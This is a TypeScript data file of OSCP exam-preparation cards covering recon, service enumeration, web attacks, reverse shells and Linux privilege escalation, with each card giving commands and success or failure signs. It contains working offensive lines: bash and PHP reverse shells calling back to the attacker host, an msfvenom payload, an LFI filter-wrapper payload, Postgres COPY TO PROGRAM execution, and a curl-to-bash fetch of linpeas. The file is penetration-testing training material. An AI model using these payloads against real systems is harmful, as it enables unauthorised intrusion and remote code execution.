import type { Technique } from "./methodology";

export const MORE_TECHNIQUES: Technique[] = [
  {
    id: "exam-points",
    section: "Exam",
    title: "Points and the clock",
    look: "One AD set and three standalones. A full standalone is local.txt plus proof.txt. AD is the large block. Chase 70 raw points until OffSec tells you otherwise. From 1 December 2026 they scale that raw total. The scaled number is their formula, not a second target you invent. Confirm the live page on the day. A finding is a path to the points you can name: full AD plus locals, not a kernel compile on one standalone while the AD password sits unused. Two hours in a compiler with the given domain creds untouched is noise. Do not invent a second scoring formula. Confirm the live page on the day.",
    cmd: `# while scans run, write this on paper
# AD: client local, client local, DC  — the big block
# standalone: local.txt = half, proof.txt = half
# pass path that does not need every box:
# full AD + three local flags
# or full AD + one full standalone + one more local`,
    alive: "You can name which 70-point combination you are chasing before hour two. That output is the finding. You can name the combination you are chasing. Use the AD user first.",
    dead: "You are two hours into one standalone kernel compile and the AD creds are still unused. That is not a finding. You are compiling on one standalone and the AD creds are unused. Stop the compile and log into the domain.",
    next: "Use the given AD user first. Standalones fill the rest. Do not save AD for the last three hours.",
  },
  {
    id: "exam-breach",
    section: "Exam",
    title: "AD is an assumed breach",
    look: "The exam hands you a domain username and password. That is the start of the AD set, not a hint to ignore. Standalones do not get that gift. A finding is [+] for the exam user on the DC. STATUS_LOGON_FAILURE on the panel password is a typo, not a reason to spray. That is noise. Domain creds do not replace a full-port scan. Do not celebrate a single [+].",
    cmd: `# put the given creds in the notes before the first spray
# then, from Kali
nxc smb <dc> -u <user> -p '<pass>'
nxc smb <cidr> -u <user> -p '<pass>'`,
    alive: "[+] domain\\user:password on the DC. You are in the domain. Enumerate, do not celebrate. That output is the finding. [+] on the DC. Enumerate and scan. Do not spray anything else first.",
    dead: "STATUS_LOGON_FAILURE on the creds from the exam panel. You typed them wrong. Check the VPN email again before you spray anything else. That is not a finding. Logon failure on the creds you were given. Recheck the panel. Do not spray.",
    next: "BloodHound and the roast cards. Also full-port scan every host. Domain creds do not replace nmap.",
  },
  {
    id: "exam-hole",
    section: "Exam",
    title: "The 45-minute hole",
    look: "A lead is alive only if the last action produced a new fact: a file, a cred, a version, a writable path. 'Still compiling' is not a fact. A finding is a new credential, a new host, or a confirmed misconfig in the last stretch of work. The same GLIBC line, the same password incorrect, or an exploit that still will not compile is noise. Still compiling is not a fact. Do not give one idea more than the hole.",
    cmd: `# when the timer in your head hits 45 minutes on one idea, write:
# what I proved:
# what is still a guess:
# next card if this dies:`,
    alive: "You can point at a new credential, a new host, or a confirmed misconfig. That output is the finding. A new cred, host, or misconfig you can point at. Stay on that fact.",
    dead: "Same error as 40 minutes ago. GLIBC, 'password incorrect', or an exploit that will not compile. That is not a finding. The error is the same as forty minutes ago. Mark the card dead. Do not restart it at 3am.",
    next: "Mark the card dead, go to the next card in that section, and leave a one-line note so you do not restart it at 3am.",
  },
  {
    id: "exam-not",
    section: "Exam",
    title: "Not this exam",
    look: "Your notes also cover Wi-Fi, ARP poison, Responder, SMB relay, AV bypass, Shellter, and thread injection. OffSec does not allow poisoning or spoofing on the exam. Wi-Fi is not an exam target. A finding on this card is that you closed the poison, relay, Wi-Fi, and injection tabs and went back to nmap, web, or the domain user. A rogue AP or a relay because the notes have a page is noise. It will not score. If SMB signing is off, note it and skip relay.",
    cmd: `# do not start
# responder
# bettercap / arpspoof
# ntlmrelayx
# aircrack / wifiphisher
# shellter, thread injection, a custom keylogger`,
    alive: "You closed that tab and went back to nmap, web, or the domain user you were given. That output is the finding. You are back on a scan, a web parameter, or the given domain user.",
    dead: "A rogue AP or a relay 'because the notes have a page on it'. That page is for other work. It will not score this exam. That is not a finding. Relay, Responder, or Wi-Fi. Stop. Do not dig those tools on this exam.",
    next: "If SMB signing is off, note it and skip relay. Find a share, a roast, or a local misconfig instead.",
  },
  {
    id: "exam-msf",
    section: "Exam",
    title: "Metasploit is not the method",
    look: "Confirm the current exam guide before you sit. The working method is manual: Penelope, impacket, nxc, a single targeted payload. Do not build a box around msfconsole. A finding is one payload format with msfconsole left closed. Searching exploit modules because searchsploit was empty is noise. The version was not vulnerable. A module will not invent a bug. Confirm the current exam guide before you sit.",
    cmd: `# listener
penelope -O -p 443
# payload only when you already know it will execute
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f exe -o shell.exe`,
    alive: "You needed one payload format and you left msfconsole closed. That output is the finding. You built one file and you are not in msfconsole. Penelope is the listener.",
    dead: "You are searching exploit modules because searchsploit was empty. The version was not vulnerable. A module will not invent a bug. That is not a finding. You are browsing modules to replace an empty searchsploit. Go back to the service card.",
    next: "Back to the service card. If you truly use a module, do it on one host and write down that you did.",
  },
  {
    id: "recon-udp",
    section: "Recon",
    title: "UDP that matters",
    look: "SNMP, TFTP, NTP, IKE, and sometimes DNS only exist on UDP. Run top 20 on every host after the TCP passes. A reply is worth one service card. A full UDP scan of 65535 is how you lose the morning. A finding is 161 answering public, or 69 accepting a get. NTP by itself, or a closed 53, is not a shell. open|filtered on everything, with onesixtyone silent, is noise. Do not scan all 65535 UDP ports. Top 20 is the pass, on every host.",
    cmd: `sudo nmap -Pn -sU --top-ports 20 -T4 -oA scans/udp <ip>
# 161 often says open|filtered. That still deserves one community-string check.
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <ip>`,
    alive: "161 replies to public, or 69 accepts a get. NTP by itself, or a closed 53, is not a shell. That output is the finding. SNMP or TFTP actually answered. Open that one service card.",
    dead: "open|filtered on everything and onesixtyone is silent. UDP is done. Do not escalate to all 65535 ports. That is not a finding. open|filtered everywhere and no community string. UDP is done. Do not widen the scan.",
    next: "If nmap only says open|filtered, run Cisco's UDP protocol scanner on the Recon page. A named reply there is a service. Silence is the same dead end. SNMP still gets one community-string check when 161 is the interesting line.",
  },
  {
    id: "recon-hosts",
    section: "Recon",
    title: "Names and /etc/hosts",
    look: "A website that only answers by hostname, or a DC that wants the domain name. The IP loads a default page and you think the app is empty. A finding is a vhost title that is real when the IP only showed the IIS or Apache default page. The same default page on the name and the IP is noise. The Host header was not the issue. Do not keep adding names.",
    cmd: `# from certificates, nmap, smb, or a redirect
echo '<ip>  app.local dc.domain.local domain.local' | sudo tee -a /etc/hosts
curl -sI http://app.local
curl -skI https://dc.domain.local
curl -s http://<name>/ | head`,
    alive: "The vhost returns a real title and the IP returned IIS/Apache default. That output is the finding. The name returns a real title. Gobuster that name, not only the IP.",
    dead: "Same default page on the name and the IP. Host header was not the issue. That is not a finding. The name and the IP match. Stop editing /etc/hosts for this host.",
    next: "Gobuster/ferox against the name, not only the IP.",
  },
  {
    id: "recon-folder",
    section: "Recon",
    title: "One folder per host",
    look: "Exam panic is lost scans. Before the first packet, make the tree. Drop every nmap file in it. A finding is a notes file that lists users, passwords, and dead ends for one address. Commands that live only in scrollback are noise. You will rescan at 2am. One folder per real address. Do not share scans between hosts.",
    cmd: `mkdir -p ~/exam/<ip>/{nmap,loot,shells}
# one real address per folder. Do not share scans between hosts.
# in each host folder, a notes.txt with:
# users:
# creds:
# dead ends:
ls -la ~/exam/<ip>/nmap ~/exam/<ip>/loot`,
    alive: "You can open one file and see users, passwords, and what you already marked dead. That output is the finding. You can open one file and see what is already dead. Tick the card only after the scans are in that folder.",
    dead: "Commands live in the terminal scrollback only. You will rescan at 2am. That is not a finding. Nothing is on disk. Do not start the next host until this folder exists.",
    next: "Tick the card in this desk when you have actually run it, not when you meant to.",
  },
  {
    id: "svc-telnet",
    section: "Services",
    title: "Telnet",
    look: "Port 23. A banner and a login. Creds you already have, or a menu that is already a shell. Do not hydra it. A finding is a login that accepts a password you already downloaded, or a root shell with no password. Login incorrect, when you have no candidates, is noise. Do not hydra port 23.",
    cmd: `telnet <ip>
# or
nc <ip> 23
nmap -Pn -sV -p 23 <ip>`,
    alive: "A login that accepts a password from a file you downloaded, or a root shell with no password. That output is the finding. A shell or a password from a file you already have. Try the same password on SSH and the web app.",
    dead: "Login incorrect and you have no candidates. Close it. That is not a finding. Login incorrect and no candidates. Close it. Do not hydra.",
    next: "Same password on SSH and the web app.",
  },
  {
    id: "svc-mail",
    section: "Services",
    title: "POP3 and IMAP",
    look: "110 and 995 are POP. 143 and 993 are IMAP. First a banner. Then one mailbox whose password you already have. You are reading mail for a password or a hostname, not attacking the protocol. The mail client linked from this card types the line and prints the raw reply. SMTP is on that client too. A finding is a message that contains a password, a hostname, or a ticket. Auth failed, or a test message with no secret, is noise. Do not brute POP or IMAP. You only open a mailbox whose password you already have.",
    cmd: `# FIRST
nc -nv <ip> 110
# TALK, POP. Typed at the mail prompt.
# USER <name>
# PASS <password from elsewhere>
# LIST
# RETR 1
# QUIT
# 995 is TLS
openssl s_client -quiet -connect <ip>:995
# IMAP
nc -nv <ip> 143
# a1 LOGIN <user> <pass>
# a2 LIST "" "*"
# a3 SELECT INBOX
# a4 FETCH 1 BODY[]
# USE IT
# a password, a hostname, or a ticket in the body. Add every address in the headers to the user list.`,
    alive: "A message with a password, a hostname, or a ticket. That output is the finding. A secret or a hostname in the body. Add every header address to the user list.",
    dead: "Auth failed, or the inbox is a test message with no secret. Do not brute POP. That is not a finding. Auth failed or the inbox is empty of secrets. Do not brute the mailbox.",
    next: "Add every name in the headers to your user list. The mail client is the same card as SMTP.",
  },
  {
    id: "svc-tftp",
    section: "Services",
    title: "TFTP",
    look: "UDP 69. No login. The first check is the enum script, because you need a filename. A config or a boot script is the win. You upload only when you already know the device runs that exact name. A finding is a file that contains a community string, a password, or a script. Transfer timed out, and the enum script listing nothing, is noise. Do not guess filenames. A put that nothing executes is not a shell.",
    cmd: `# FIRST
sudo nmap -Pn -sU -p 69 --script tftp-enum <ip>
# TALK
atftp --get -r <file> -l loot/<file> <ip>
tftp <ip>
# get <file>
# put <file>   only if that name is executed
# USE IT
# a community string, a password, or a script you can read
# a successful put that nothing executes is not a shell. Confirm the far side.`,
    alive: "A file lands and it contains a community string, a password, or a script. That output is the finding. A file with a secret or a script. Read it. Upload only if you already know that name is executed.",
    dead: "Transfer timed out and the enum script lists nothing. Stop guessing filenames. That is not a finding. No names and the transfer times out. Stop guessing.",
    next: "Read the file. Do not upload a shell unless you already know the device executes it.",
  },
  {
    id: "svc-redis",
    section: "Services",
    title: "Redis",
    look: "6379 without a password. INFO tells you. CONFIG only matters if the course path (cron or authorized_keys) is actually writable from Redis. A finding is no NOAUTH, a redis_version, and a dir you can actually abuse, or a key that holds a password. NOAUTH Authentication required, or AUTH failing with passwords you know, is noise. A write that never appears on the far side is noise. Do not CONFIG SET until you have confirmed the directory.",
    cmd: `redis-cli -h <ip> INFO server
redis-cli -h <ip> CONFIG GET dir
redis-cli -h <ip> CONFIG GET dbfilename
redis-cli -h <ip> INFO keyspace
redis-cli -h <ip> --scan --pattern '*pass*' | head`,
    alive: "NOAUTH is absent, you get a redis_version, and dir is a path you can abuse (for example /var/lib/redis or a web root). That output is the finding. Unauthenticated Redis and a path or a key you can use. Confirm the file on the far side before you call it a shell.",
    dead: "NOAUTH Authentication required, or AUTH with your known passwords fails. Redis is closed. That is not a finding. AUTH is required and your known passwords fail. Redis is closed. Do not brute it.",
    next: "If you go for keys or a cron file, confirm on the far side that the file changed. A write that never lands is dead.",
  },
  {
    id: "svc-rsync",
    section: "Services",
    title: "rsync",
    look: "873. Anonymous modules. Same idea as a share: list, pull, read. A finding is a module you can read, and a file that contains a password, or a writable module a cron or a web root consumes. auth failed, when you have no secret, is noise. Do not brute rsync.",
    cmd: `rsync rsync://<ip>/
rsync -av rsync://<ip>/<module> ./loot/
rsync -av --list-only rsync://<ip>/<module>/`,
    alive: "A module name and files you can read. Sometimes you can write. That output is the finding. Files you can read, or a write into a path something executes. Grep the copies, then stop.",
    dead: "@ERROR: auth failed and you have no secret. Skip. That is not a finding. auth failed and you have no secret. Skip. Do not guess modules.",
    next: "Grep the copies for passwords. If the module is writable, see if a cron or a web root consumes it.",
  },
  {
    id: "svc-vnc",
    section: "Services",
    title: "VNC",
    look: "5900 or 5901. First, does it demand a password. No auth, or a password you already stole from a file. The win is the logged-on desktop. This is not VPN. 1194 is not this card. A finding is a screen with a logged-on user, or a password file you can see. Authentication failed is noise. Do not throw rockyou at VNC in the first hour. 1194 is not this card. An 8-byte password blob is the one script you practised, not a wordlist.",
    cmd: `# FIRST
nmap -Pn -p 5900,5901 --script vnc-info,vnc-title <ip>
# TALK
vncviewer <ip>:5900
# a password sitting in cleartext in a config you already stole
# an 8-byte .vnc/passwd is the fixed-key DES blob. Use the one script you practised. Do not hydra.
# an open document, a password manager, a shell on the desktop
# then SSH or RDP with that password if the GUI is slow
# do not hydra VNC`,
    alive: "The screen opens and a user is logged on, or a password file is visible. That output is the finding. A logged-on desktop or a visible password. Take it to SSH or RDP if the GUI is slow.",
    dead: "Authentication failed. Do not throw rockyou at VNC in the first hour. That is not a finding. Authentication failed. Do not hydra VNC.",
    next: "Take the password or the open document. Then use SSH or RDP if it is cleaner.",
  },
  {
    id: "svc-postgres",
    section: "Services",
    title: "Postgres",
    look: "5432 from Kali. psql is the client. postgres with password postgres, an empty password, or the one from a config. usesuper has to be true before COPY TO PROGRAM. A normal login is rows, not root. A finding is a prompt and a table of users, or a password column. password authentication failed, when you only try passwords you already hold, is noise after those tries. usesuper must be true before COPY TO PROGRAM. A normal login is rows, not root. Do not hydra 5432.",
    cmd: `# FIRST
nc -nv <ip> 5432
psql -h <ip> -p 5432 -U postgres -d postgres
# password: empty, then postgres, then the config password. Nothing else.
# INSIDE. Backslash commands have no semicolon.
\\conninfo
\\l
\\c <db>
\\dt
SELECT current_user, usesuper FROM pg_user;
SELECT usename FROM pg_user;
# USE IT. Only when usesuper is t.
COPY (SELECT '') TO PROGRAM 'id';
# a password column is the identify builder
psql -h <ip> -p 5432 -U postgres -d postgres -c 'SELECT current_user, usesuper FROM pg_user;'`,
    alive: "You get a prompt and a table of users, or a password column. That output is the finding. Rows or a password. COPY TO PROGRAM only if usesuper is t.",
    dead: "password authentication failed. Try only passwords you already hold. That is not a finding. Authentication failed for the passwords you hold. Do not hydra Postgres.",
    next: "Read the data. COPY ... PROGRAM is a lead only if your user is a superuser. Check `SELECT current_user, usesuper FROM pg_user`.",
  },
  {
    id: "svc-rpc",
    section: "Services",
    title: "RPC and null SMB",
    look: "135 plus 139/445. Anonymous RPC still leaks users on some lab hosts. Users become the spray list later, not a wordlist to brute now. A finding is real usernames or a share you did not see in smbclient. NT_STATUS_ACCESS_DENIED and enumdomusers failing is noise. Null is closed. Save names. Do not spray them yet.",
    cmd: `rpcclient -U "" -N <ip>
# enumdomusers
nxc smb <ip> -u '' -p '' --users
enum4linux-ng -A <ip>`,
    alive: "A list of real usernames, or a share you did not see in smbclient. That output is the finding. A username list or a new share. Save it. Do not spray.",
    dead: "NT_STATUS_ACCESS_DENIED and enumdomusers fails. Null session is closed. Use creds you find elsewhere. That is not a finding. Access denied on null. Use creds from somewhere else. Do not brute RPC.",
    next: "Save the names. Do not spray yet.",
  },
  {
    id: "svc-krb",
    section: "Services",
    title: "Port 88 means AD",
    look: "Kerberos open. This host is part of a domain. Do not searchsploit 'kerberos' and do not treat it as a standalone CVE. A finding is 88/tcp open and nxc accepting the domain user. 88 filtered and WORKGROUP is noise. This is not a standalone Kerberos CVE. Do not searchsploit kerberos.",
    cmd: `nmap -p 88,389,445,3389,5985 <ip>
# after you have the exam user
nxc smb <ip> -u <user> -p '<pass>'`,
    alive: "88/tcp open and nxc accepts the domain user. That output is the finding. The domain user works. Switch to the AD section and keep HTTP and SMB on this host.",
    dead: "88 filtered and the machine is WORKGROUP. Not a domain controller. That is not a finding. No Kerberos and the machine is WORKGROUP. Do not treat it as a DC.",
    next: "Switch to the Active Directory section. Keep enumerating HTTP and SMB on the same host.",
  },
  {
    id: "web-finger",
    section: "Web",
    title: "Fingerprint before brute force",
    look: "Server header, title, cookies, robots, a comment in the HTML. The directory list is useless if you never learned the product. A finding is a product name and version, or a robots path that is not linked from the home page. Server: Apache and an empty body is noise. Then you brute directories. Do not run nikto and watch it.",
    cmd: `whatweb -a 3 http://<ip>
curl -sI http://<ip>
curl -s http://<ip>/robots.txt
curl -s http://<ip>/ | head -c 2000`,
    alive: "A product name and version, or a robots path that is not linked from the homepage. That output is the finding. A product or a hidden robots path. searchsploit the product. Read the home page while a directory list runs.",
    dead: "Server: Apache and an empty body. Then you brute directories. You do not run nikto and wait. That is not a finding. A generic server header and an empty body. Do not wait on nikto. One directory list, then read.",
    next: "searchsploit the product. Start ferox in the background and read the homepage properly while it runs.",
  },
  {
    id: "web-dirs",
    section: "Web",
    title: "Directories and extensions",
    look: "Hidden paths and backup files. Extensions are the difference between a 404 and a source leak: php, txt, bak, old, zip, config. A finding is 200 or 301 on /backup, /admin, /.git, or a .bak of a page you saw. Only / and /index and a pile of 404s is noise. Do not start the big wordlist until the rest of the port is dead. Download every 200 that is not an image.",
    cmd: `feroxbuster -u http://<ip> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,html,txt,bak,old -t 50 -o ferox.txt
# IIS
feroxbuster -u http://<ip> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x asp,aspx,txt,config -t 50`,
    alive: "200 or 301 on /backup, /admin, /.git, or a .bak of a page you already saw. That output is the finding. A real path. Read it. A parameter on that page is the next card, not a bigger wordlist.",
    dead: "Only / and /index and a pile of 404s. Do not start the big wordlist 'just in case' until the rest of the port is dead. That is not a finding. Nothing but 404s. Do not start a second, larger list yet.",
    next: "Download every 200 that is not an image. Read it. A parameter, a POST body, a cookie, or a Host header is the wfuzz builder on this page, not a bigger directory list.",
  },
  {
    id: "web-git",
    section: "Web",
    title: "Exposed git",
    look: "/.git/HEAD returns refs/heads/main. The site is the repo. Source and old passwords live in history. A finding is ref: refs/heads and objects on disk, then a password or a key in history. 404 or a 403 HTML page is noise. There is no repo. Do not run git-dumper on a 404.",
    cmd: `curl -s http://<ip>/.git/HEAD
# if that prints a ref
git-dumper http://<ip>/.git ./repo
cd repo && git log -p | head
git -C repo log -S password --oneline | head`,
    alive: "ref: refs/heads/master and git-dumper writes objects. That output is the finding. A ref and a dump. Search for password, key, and TODO. A DB password is the next login.",
    dead: "404 or a 403 HTML page. There is no repo. That is not a finding. 404 or an HTML 403. Stop. There is no repository.",
    next: "Search the dump for password, key, and TODO. A leaked DB password is the next login.",
  },
  {
    id: "web-wrap",
    section: "Web",
    title: "PHP wrappers",
    look: "An LFI that is include() and not a raw file read. Wrappers turn the filter into source code, which is where the password sits. A finding is base64 that decodes to <?php and a password or a config include. A parameter that only reflects a string, or php:// stripped, is not LFI. That is noise. Log poison only after you have confirmed the log path is included.",
    cmd: `curl -s 'http://<ip>/page.php?file=php://filter/convert.base64-encode/resource=index.php' | base64 -d
# also try
# ....//....//....//etc/passwd
# /var/log/apache2/access.log   after you poison the User-Agent`,
    alive: "Base64 decodes to <?php and a password or an include of a config file. That output is the finding. PHP source and a secret. Log into the app or the database with it.",
    dead: "The parameter only reflects a string, or php:// is stripped. It is not LFI. That is not a finding. The wrapper is stripped or the parameter only reflects. Do not call it LFI.",
    next: "The config password logs you into the app or the database. Log poison only if you already confirmed the log path is included.",
  },
  {
    id: "web-sqlmap",
    section: "Web",
    title: "sqlmap is not the exam",
    look: "The current OSCP+ guide lists sqlmap with the automatic exploitation tools. Do not run it on the exam or while writing the exam report. The SQLi 1 to 6 cards are the method. This card exists so you do not follow the old note. A finding on this card is that you closed sqlmap and finished the manual SQLi cards. Watching sqlmap because the page did not change is noise. If SQLi 1 was identical and not slow, the parameter is dead. sqlmap will not invent the bug. Do not run it on the exam.",
    cmd: `# exam: do not run
# sqlmap -u 'http://<ip>/item.php?id=1' --batch --dbs
# a lab you are allowed to automate, and only after SQLi 1 already proved the parameter:
# sqlmap -u 'http://<ip>/item.php?id=1' --batch --technique=U --dbs`,
    alive: "You closed it and finished SQLi 2, 3, or 4 by hand. That output is the finding. You are on SQLi 2, 3, or 4 by hand.",
    dead: "You are watching sqlmap because the manual page did not change. If SQLi 1 was identical and not slow, the parameter is dead. sqlmap will not invent the bug. That is not a finding. sqlmap is running. Stop it. If the manual proof was empty, the parameter is dead.",
    next: "Check the exam guide the week you sit, in case the wording moves. Until it allows sqlmap, the manual cards stay the path.",
  },
  {
    id: "web-idor",
    section: "Web",
    title: "IDOR",
    look: "An id, uid, file, or account number in the query or the JSON. Change it by one. This is also the API BOLA check. You want another user's object, not a new bug class. A finding is another user's email, a file you do not own, or an admin-only field. 401, or your own object again, means authorisation is checked. That is noise. Do not walk every integer.",
    cmd: `# you are user id 15
curl -s http://<ip>/api/users/15 -H 'Cookie: session=...'
curl -s http://<ip>/api/users/14 -H 'Cookie: session=...'
curl -s http://<ip>/download?file=15.txt
curl -s http://<ip>/download?file=1.txt`,
    alive: "User 14's email, a file you do not own, or an admin-only field. That output is the finding. One neighbour object's secret. Use it once.",
    dead: "401 or your own object again. Authorisation is checked. Skip. That is not a finding. 401 or your own data. Skip. Do not loop ids.",
    next: "The other object's secret is a password or a path to an admin function.",
  },
  {
    id: "web-wp",
    section: "Web",
    title: "WordPress",
    look: "/wp-login.php or a generator meta tag. Users, plugins, and a weak admin password. Do not pentest WordPress core for sport. A finding is a username plus an outdated plugin with a matching unauth bug, or a login that works. wpscan finishing with current plugins is noise. No rockyou against xmlrpc.",
    cmd: `wpscan --url http://<ip> --enumerate u,vp --plugins-detection mixed
# only if you have a small password list from the box
wpscan --url http://<ip> -U admin -P passwords.txt`,
    alive: "A username plus an outdated plugin that searchsploit actually has a matching unauth bug for, or a login that works. That output is the finding. One plugin bug or a working login. Theme editor or file manager if you are in. Do not pentest core for sport.",
    dead: "wpscan finishes and every plugin is current. No rockyou against xmlrpc. That is not a finding. Plugins are current. Do not point rockyou at xmlrpc.",
    next: "Exploit the one plugin, or use the login and look for a theme editor / file manager.",
  },
  {
    id: "web-tomcat",
    section: "Web",
    title: "Tomcat manager",
    look: "8080 and a /manager/html 401. A handful of default pairs, then creds you found. A WAR upload is the shell. A finding is 200 and a deploy form. 401 on every pair you actually possess is noise. Do not hydra the manager.",
    cmd: `curl -sI http://<ip>:8080/manager/html
curl -sI http://<ip>:8080/host-manager/html
# try, one at a time, from notes you already have:
# tomcat:s3cret   tomcat:tomcat   admin:admin
curl -u 'tomcat:s3cret' http://<ip>:8080/manager/html | head
curl -sI http://<ip>:8080/manager/text`,
    alive: "200 and the HTML lists Applications and a deploy form. That output is the finding. The manager lists applications. One small WAR to Penelope.",
    dead: "401 on every pair you actually possess. Do not start hydra on manager. That is not a finding. 401 on the passwords you have. Do not hydra /manager/html.",
    next: "Upload a small WAR that calls back to Penelope. If the manager is HTML-only, use the text interface the page documents.",
  },
  {
    id: "web-jenkins",
    section: "Web",
    title: "Jenkins",
    look: "8080 or 8443, a Jenkins title, or X-Jenkins header. Script console or a build that runs your command. Anonymous read is not always anonymous execute. A finding is the script console form. A login wall, when you have no password, is noise. Directory brute will not invent the console. Anonymous read is not anonymous execute.",
    cmd: `curl -sI http://<ip>:8080 | head
curl -s http://<ip>:8080/script | head
# with creds
curl -u 'user:pass' http://<ip>:8080/script
curl -sI http://<ip>:8080/script`,
    alive: "The script console form loads. A Groovy reverse shell is the next step you already practised. That output is the finding. The console loads. One command to prove id, then a shell. Do not paste five payloads.",
    dead: "Login wall and you have no password. Directory brute will not invent the console. That is not a finding. Login required and you have no password. Stop.",
    next: "One command to prove id, then a shell. Do not paste five payloads.",
  },
  {
    id: "web-csrf",
    section: "Web",
    title: "CSRF is usually dead here",
    look: "A state-changing request with no token. On OSCP this almost never gets the first shell. It matters only if you already have a way to make a logged-in admin submit it. A finding is a state change that succeeds with the token removed, and an admin who will hit your page. No second user is noise. CSRF cannot escalate you. Do not build a lure.",
    cmd: `# compare a change-password or add-user request
# with and without the csrf parameter`,
    alive: "The action succeeds with the token removed, AND an admin will hit your page. That output is the finding. The action sticks with no token and a privileged user will submit it.",
    dead: "No second user exists. CSRF cannot escalate you. Skip. That is not a finding. There is no second user, or the token is required. Skip. Go back to LFI, SQLi, upload, and creds.",
    next: "Go back to LFI, SQLi, upload, and creds.",
  },
  {
    id: "web-nikto",
    section: "Web",
    title: "Nikto in the background",
    look: "A noisy checklist. Start it, do not watch it. You already know the interesting headers from curl. A finding is one path or method nikto names that you then confirm by hand. A list of missing X-Frame-Options is noise. It does not get a shell. Do not read nikto line by line during the exam.",
    cmd: `nikto -h http://<ip> -o nikto.txt &`,
    alive: "It later names a path or a method you had not seen, and you confirm it by hand. That output is the finding. One new path you confirmed with curl. Close the rest.",
    dead: "A list of missing X-Frame-Options. That does not get a shell. Do not read it line by line during the exam. That is not a finding. Missing headers. Do not dig the report.",
    next: "Confirm one finding. Close the rest.",
  },
  {
    id: "sh-which",
    section: "Shells",
    title: "Match the shell to the box",
    look: "What actually exists. A bash payload on a Windows host is dead. A PowerShell payload on a tiny Linux box is dead. A finding is the first of bash, python3, php, or powershell that which or where actually prints. which printing nothing, while you keep pasting bash into cmd.exe, is noise. One payload, and Penelope is listening before you fire it.",
    cmd: `# Linux
which bash python3 python php nc curl wget 2>/dev/null
# Windows
where powershell
where certutil`,
    alive: "bash and /dev/tcp, or python3, or powershell. You pick the first one that exists. That output is the finding. A binary that exists. Use that one payload.",
    dead: "which prints nothing useful and you keep pasting bash into cmd.exe. That is not a finding. The payload type does not exist on the box. Do not keep pasting it.",
    next: "Penelope is listening before you fire the payload. One payload.",
  },
  {
    id: "sh-bash",
    section: "Shells",
    title: "Bash callback",
    look: "bash is installed and the host can reach your VPN IP. This is the default Linux callback. A finding is a Penelope session and id as the web or service user, not root. No connection is usually a wrong LHOST. That is noise. Test with curl to your Kali IP from the host before you paste the payload again.",
    cmd: `bash -c 'bash -i >& /dev/tcp/<KALI>/443 0>&1'
curl -m 3 -sI http://<KALI>/`,
    alive: "Penelope shows a session and id prints the web or service user, not root. That output is the finding. A session as the service user. TTY if needed, then the Linux order. You are not root yet.",
    dead: "No connection. Test reachability with curl http://<KALI>/ from the host. Wrong LHOST is the usual cause. That is not a finding. Nothing connects. Prove the host can reach Kali before another payload.",
    next: "TTY card if Penelope did not already upgrade it. Then Linux order.",
  },
  {
    id: "sh-php",
    section: "Shells",
    title: "PHP callback",
    look: "You can run PHP: an upload, a page, or php -r. Use it when bash is missing. A finding is a session as www-data, apache, or nginx. php not in the path, or outbound 443 blocked, is noise. Try a port you already saw allowed. Do not assume you are root.",
    cmd: `php -r '$sock=fsockopen("<KALI>",443);proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);'`,
    alive: "Session opens as the web user (www-data, apache, nginx). That output is the finding. A session as the web user. Start the Linux order.",
    dead: "php is not in the path, or the host blocks outbound 443. Try the port you already saw allowed, often 80 or 53 only if you tested it. That is not a finding. php is missing or the port is blocked. Do not keep the same one-liner.",
    next: "You are not root. Start the Linux order.",
  },
  {
    id: "sh-ps",
    section: "Shells",
    title: "PowerShell callback",
    look: "A Windows host where you can run PowerShell. Generate the encoded line. Do not write the encoder by hand in the exam. A finding is a Penelope session and whoami as the service account or the user, not SYSTEM. Execution policy is not why a reverse shell failed. A wrong LHOST, an x86 payload on x64, or a 441-byte file is why. That is noise. Do not encode by hand.",
    cmd: `# on Kali, from your notes or revshells.com style one-liner you already saved
# listener first
penelope -O -p 443
where.exe powershell
where.exe certutil`,
    alive: "Penelope gets a session and whoami is the service account or the user, not SYSTEM. That output is the finding. A session as the user you expected. whoami /priv immediately.",
    dead: "Execution policy is not why a reverse shell failed. A wrong LHOST or a payload for x86 on an x64 box is why. 'cannot execute' on a 441-byte file is a bad download. That is not a finding. The file will not run or nothing connects. Check LHOST, arch, and size. Do not blame execution policy.",
    next: "whoami /priv immediately.",
  },
  {
    id: "lin-pkexec",
    section: "Linux",
    title: "pkexec version check",
    look: "pkexec is SUID and polkit is the old vulnerable build, and every misconfig card is dead. This is PwnKit, a polkit bug, still not 'try linux-exploit-suggester and pick one'. A finding is pkexec setuid root and a version that matches the public local bug you practised, on a box whose misconfig list is already dead. pkexec not setuid, or a current distro, is noise. A stock SUID list that includes pkexec is normal. The version is the test, not the path. One PoC. If it fails, stop.",
    cmd: `find / -perm -4000 -type f 2>/dev/null | grep pkexec
pkexec --version
ls -la $(command -v pkexec)`,
    alive: "pkexec is SUID root and the version matches the public local bug you practised, on a box with nothing else alive. That output is the finding. SUID pkexec at the vulnerable version, and nothing else is alive. One PoC.",
    dead: "pkexec is not SUID, or the distro is current. Skip. A standard SUID list that includes pkexec is normal. The version is the test, not the path. That is not a finding. Not setuid, or the distro is current. Do not chain this into a kernel hole.",
    next: "One PoC. If it fails, stop. Do not chain it into a kernel rabbit hole.",
  },
  {
    id: "lin-peas-read",
    section: "Linux",
    title: "Reading linpeas",
    look: "99% is red because the script is loud. You are confirming a short list: sudo -l, SUID outside the standard set, caps, cron, passwords, docker, interesting listeners. A finding is a line you can re-run by hand and get the same fact without linpeas. A wall of red kernel CVEs on a patched Ubuntu, or a writable path that is not writable when you touch it, is noise. Do not treat colour as a vulnerability.",
    cmd: `curl -sL http://<KALI>/linpeas.sh | bash -s -- -a 2>/dev/null | tee /tmp/peas.txt
grep -n -i -E 'NOPASSWD|SUID|cap_setuid|cron|password|docker|writable' /tmp/peas.txt | head`,
    alive: "A line you can re-run by hand and get the same fact without linpeas. That output is the finding. One line the matching card confirms. Stay on that card.",
    dead: "A wall of red kernel CVEs on a patched Ubuntu, or 'writable /usr/bin' that is actually not writable when you touch it. That is not a finding. Red kernel text, or a path you cannot write. If you cannot confirm it, it is dead.",
    next: "Re-run the one finding with the matching card. If you cannot confirm it, it is dead.",
  },
  {
    id: "lin-pspy",
    section: "Linux",
    title: "pspy",
